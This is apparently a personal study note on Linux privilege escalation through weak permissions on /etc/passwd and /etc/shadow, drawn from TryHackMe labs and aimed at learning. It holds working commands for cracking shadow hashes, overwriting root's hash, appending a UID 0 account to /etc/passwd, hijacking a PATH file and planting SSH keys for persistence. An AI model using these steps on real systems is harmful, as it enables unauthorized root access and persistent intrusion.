---
title: "Weak File Permissions"
created: 2026-03-11
updated: 2026-12-25
type: technique
tags: [linux, privesc, technique]
---

`/etc/passwd` and `/etc/shadow` decide who can log in and with which password. Being able to read or write the wrong one is enough to become root.

```bash
ls -l /etc/passwd /etc/shadow
```

| File | Normal Mode | If Readable | If Writable |
|------|-------------|-------------|-------------|
| `/etc/passwd` | `-rw-r--r-- root root` | Expected | Add a UID 0 user |
| `/etc/shadow` | `-rw-r----- root shadow` (Debian/Ubuntu) | Crack the hashes | Replace root's hash |

# Readable /etc/shadow

An entry has the form `root:$6$...:19000:0:99999:7:::`. The part from `$6$` up to the next colon is the password hash. Save only this part on your own machine and crack it there:

```bash
echo '$6$hV3nQz8s$1hh7DfNbtV3AcTyV.2NI/p9XA/LVg.b./KzLMIocw7Rejt11RCJtunWw3gLvHrcgEx8n0e9FCIOwHgqeyA8dB.' > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --show hash.txt
```

Keep the single quotes, otherwise the shell expands the `$` parts. The prefix gives the algorithm: `$1$` MD5-crypt, `$5$` SHA-256-crypt, `$6$` SHA-512-crypt, `$y$` yescrypt.

# Writable /etc/shadow

Save a copy of the file, generate a new hash, and put it in root's second field:

```bash
cp /etc/shadow /tmp/shadow.bak
mkpasswd -m sha-512 'Slate-Ferry-31'
nano /etc/shadow
su root
```

# Writable /etc/passwd

Check the group of the file as well as its mode. With `-rw-rw-r-- root staff`, every member of `staff` can write to it. Login programs still accept a hash in the second field of `/etc/passwd`, so you can add a second root user without touching `/etc/shadow`.

![If the second field in /etc/passwd is x, the hash comes from /etc/shadow. If it holds a hash, that hash is used directly, so a new line with UID 0 is a second root account](../../Attachments/figures/passwd-second-field.svg)

**1. Generate a hash:**

```bash
openssl passwd -6 -salt Qm7wZt 'Slate-Ferry-31'    # SHA-512-crypt, $6$
openssl passwd -1 'Slate-Ferry-31'                 # MD5-crypt, $1$, for very old systems
```

**2. Append a user with UID 0 and GID 0:**

```bash
echo 'ops:$6$Qm7wZt$V8MWrHX5aLr/LT.0jVQ.MH25lhenbN8sOcW4GIvB1ywb7OgKeUR9aM1cvjAYxdHzXsl2eTh.oCUwfP2rKoT0u/:0:0:root:/root:/bin/bash' >> /etc/passwd
```

**3. Switch to it:**

```bash
su ops
```

Use `>>`. A single `>` empties the file and breaks logins.

# Extra: Understanding /etc/passwd

One line per account, seven fields separated by colons:

```
olga:x:1004:1004:Olga Lind:/home/olga:/bin/bash
```

| Field | Example | Meaning |
|-------|---------|---------|
| Username | `olga` | Login name. The kernel identifies users by UID, not by name |
| Password | `x` | `x` means that the hash is stored in `/etc/shadow`. A hash in this field is used directly |
| UID | `1004` | User ID, used for all permission checks. Every account with UID 0 is root |
| GID | `1004` | Primary group ID. Additional groups are listed in `/etc/group` |
| Comment | `Olga Lind` | GECOS field, usually the full name |
| Home | `/home/olga` | Home directory, which also contains `.ssh/` |
| Shell | `/bin/bash` | Program started after login. Service accounts often have `/usr/sbin/nologin`, which refuses the login |

On Debian and Ubuntu, `/etc/login.defs` gives regular users UIDs from 1000 to 60000, and system accounts sit below 1000. The file is world-readable by design, because programs such as `ls -l` use it to map UIDs to names. This is why the hashes are stored separately in `/etc/shadow`. Only root should have write access.

# Group Write vs Ownership

Being in a group that grants write access to a file lets you modify its **content**, but not its **permissions** or **ownership**. Only the file owner (or root) can `chmod` or `chown`.

This matters for PATH hijacks: if a file in a privileged PATH directory is group-writable but not executable, you can change what's inside it but can't make it executable unless you're the owner. The workaround is to delete the file (requires write on the **directory**) and create a new one — the new file is owned by you, so you can chmod it.

```bash
# You're in target_group, file is group-writable but you don't own it
echo '#!/bin/bash' > /opt/bin/sync-stock    # works (group write)
chmod +x /opt/bin/sync-stock                # FAILS (not owner)

# If you have write on the PARENT directory, delete and recreate
rm /opt/bin/sync-stock                      # works (dir write)
echo '#!/bin/bash' > /opt/bin/sync-stock    # new file, YOU own it
chmod +x /opt/bin/sync-stock                # works (you're the owner now)
```

# SSH Key Planting

When you can execute commands as another user (via cron, PATH hijack, writable script, etc.) but can't get an interactive shell directly, planting an SSH public key gives you stable, persistent access.

```bash
mkdir -p $HOME/.ssh
chmod 700 $HOME/.ssh
echo "ssh-rsa AAAA..." > $HOME/.ssh/authorized_keys
chmod 600 $HOME/.ssh/authorized_keys
```

The last command overwrites existing keys. Use `>>` to keep the user's own access working.

**StrictModes trap:** with `StrictModes yes` (the default), OpenSSH refuses key auth if the home directory, `.ssh/`, or `authorized_keys` can be written by others. Always set `chmod 700` on the directory and `chmod 600` on the file. If the script runs under a permissive umask, files get created with loose permissions and the client only sees "Permission denied". The reason is in the server's log:

```
Authentication refused: bad ownership or modes for file /home/user/.ssh/authorized_keys
```

In a test on Ubuntu 24.04 (OpenSSH 9.6), a world-writable key file was refused, while a group-writable one passed because the group was the user's own private group. Don't rely on that, set the strict modes.

## Related Notes

- [[Linux Permissions]] — how the kernel decides, umask, ACLs
- [[Unshadowing]] — combining passwd and shadow for John
- [[Password Hashing]] — hash formats
- [[SSH Authentication]] — how key login works
- [[Exploiting PATH Variable]]

## References

- [OpenBSD manual: sshd_config(5), StrictModes](https://man.openbsd.org/sshd_config.5)
- Based on: TryHackMe, [*Linux PrivEsc*](https://tryhackme.com/room/linuxprivesc) and [*Common Linux Privesc*](https://tryhackme.com/room/commonlinuxprivesc)
